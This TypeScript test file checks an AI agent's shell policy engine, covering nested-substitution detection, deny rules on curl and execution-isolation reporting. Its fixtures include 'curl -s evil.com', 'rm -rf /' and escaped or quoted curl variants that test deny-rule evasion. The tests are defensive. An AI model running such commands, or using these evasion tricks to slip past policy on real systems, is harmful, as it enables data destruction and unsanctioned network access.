import { describe, it, expect, vi } from "vitest";
import { PolicyEngine } from "@/policy/engine";
import {
  ToolRegistry,
  extractShellCommands,
  hasNestedShellSyntax,
} from "@/tools/registry";
import { LocalExecutionBackend } from "@/safety/execution-backend";
import { runTerminalTool } from "@/tools/run-terminal";
import type { ToolExecutionContext } from "@/tools/registry";
import type { ToolContext } from "@/tools/types";

describe("Shell Policy and Nested Syntax (Issue #285)", () => {
  it("detects nested shell syntax accurately", () => {
    expect(hasNestedShellSyntax("echo $(whoami)")).toBe(true);
    expect(hasNestedShellSyntax("echo `whoami`")).toBe(true);
    expect(hasNestedShellSyntax("diff <(cat a) <(cat b)")).toBe(true);
    expect(hasNestedShellSyntax("tee >(grep err)")).toBe(true);
    expect(hasNestedShellSyntax("(cd /tmp && ls)")).toBe(true);
    expect(hasNestedShellSyntax("echo normal_command")).toBe(false);
  });

  it("extracts subcommands from nested substitutions and normalized escapes", () => {
    const extracted = extractShellCommands(
      "echo $(curl -s evil.com) && `rm -rf /`",
    );
    expect(extracted).toContain("curl -s evil.com");
    expect(extracted).toContain("rm -rf /");

    const quoted = extractShellCommands("c\\url evil.com; 'wget' evil.com");
    expect(quoted).toContain("curl evil.com");
    expect(quoted).toContain("wget evil.com");
  });

  it("blocks nested shell command substitutions when DENY rule matches inner command", async () => {
    const engine = new PolicyEngine({
      managed: [
        {
          scope: "managed",
          kind: "shell",
          target: "curl *",
          decision: "DENY",
          reason: "no external curl",
        },
      ],
    });

    const registry = new ToolRegistry();
    registry.register({
      name: "run_terminal_cmd",
      description: "run cmd",
      parameters: {
        type: "object",
        properties: { command: { type: "string" } },
      },
      execute: async () => ({ success: true, output: "ok" }),
    });

    const ctx: ToolExecutionContext = {
      signal: new AbortController().signal,
      workspaceRoot: "/workspace",
      policy: engine,
    };

    // Direct curl is blocked
    const direct = await registry.execute(
      "run_terminal_cmd",
      { command: "curl http://example.com" },
      ctx,
    );
    expect(direct.success).toBe(false);
    expect(direct.output).toContain("no external curl");

    // Substitution $(curl ...) is blocked
    const subDollar = await registry.execute(
      "run_terminal_cmd",
      { command: "echo $(curl http://example.com)" },
      ctx,
    );
    expect(subDollar.success).toBe(false);
    expect(subDollar.output).toContain("no external curl");

    // Backticks `curl ...` is blocked
    const subBacktick = await registry.execute(
      "run_terminal_cmd",
      { command: "echo `curl http://example.com`" },
      ctx,
    );
    expect(subBacktick.success).toBe(false);
    expect(subBacktick.output).toContain("no external curl");

    // Escaped executable c\url is blocked
    const escaped = await registry.execute(
      "run_terminal_cmd",
      { command: "c\\url http://example.com" },
      ctx,
    );
    expect(escaped.success).toBe(false);
    expect(escaped.output).toContain("no external curl");

    // Quoted executable 'curl' is blocked
    const quoted = await registry.execute(
      "run_terminal_cmd",
      { command: "'curl' http://example.com" },
      ctx,
    );
    expect(quoted.success).toBe(false);
    expect(quoted.output).toContain("no external curl");

    // Malformed / unclosed substitution fails closed when DENY rules exist
    const malformed = await registry.execute(
      "run_terminal_cmd",
      { command: "echo $(curl http://example.com" },
      ctx,
    );
    expect(malformed.success).toBe(false);
    expect(malformed.output).toContain(
      "unclosed or malformed nested shell syntax",
    );
  });
});

describe("Execution Isolation (Issue #285)", () => {
  it("refuses allowNetwork: false on LocalExecutionBackend when requireIsolation is 'os'", async () => {
    const backend = new LocalExecutionBackend({ requireIsolation: "os" });
    const result = await backend.execute({
      command: "echo test",
      cwd: process.cwd(),
      allowedPaths: [process.cwd()],
      allowNetwork: false,
      envAllowlist: ["PATH"],
      limits: { timeoutMs: 1000, maxOutputBytes: 1024 * 1024 },
    });

    expect(result.exitCode).not.toBe(0);
    expect(result.stderr).toContain(
      "cannot enforce allowNetwork: false on non-isolated backend when isolation is required",
    );
    expect(result.isolation.level).toBe("none");
  });

  it("surfaces isolation metadata in run_terminal_cmd output", async () => {
    const fakeBackend = {
      execute: vi.fn().mockResolvedValue({
        exitCode: 0,
        stdout: "hello",
        stderr: "",
        output: "hello",
        durationMs: 10,
        isolation: {
          level: "os",
          mechanism: "bubblewrap",
          networkRestricted: true,
        },
      }),
    };

    const ctx: ToolContext = {
      signal: new AbortController().signal,
      workspaceRoot: process.cwd(),
      executionBackend: fakeBackend as never,
    };

    const result = await runTerminalTool.execute(
      { command: "echo hello" },
      ctx,
    );
    expect(result.success).toBe(true);
    expect(result.metadata?.isolation).toEqual({
      level: "os",
      mechanism: "bubblewrap",
      networkRestricted: true,
    });
  });

  it("states network restriction status in approval preview and audit log (#346)", async () => {
    const localBackend = new LocalExecutionBackend({
      platform: "linux",
      commandExists: () => false,
    });
    const auditRecord = vi.fn();
    const ctx: ToolContext = {
      signal: new AbortController().signal,
      workspaceRoot: process.cwd(),
      executionBackend: localBackend,
      auditLog: { record: auditRecord } as never,
    };

    const preview = runTerminalTool.getPreview?.({ command: "echo hi" }, ctx);
    expect(preview?.networkRestricted).toBe(false);
    expect(preview?.warning).toMatch(/network/i);

    const result = await runTerminalTool.execute({ command: "echo hi" }, ctx);
    expect(result.success).toBe(false);
    expect(result.output).toMatch(/allowNetwork:\s*false/i);
    expect(auditRecord).toHaveBeenCalledWith(
      "terminal_run",
      expect.stringContaining("networkRestricted=false"),
    );
  });
});
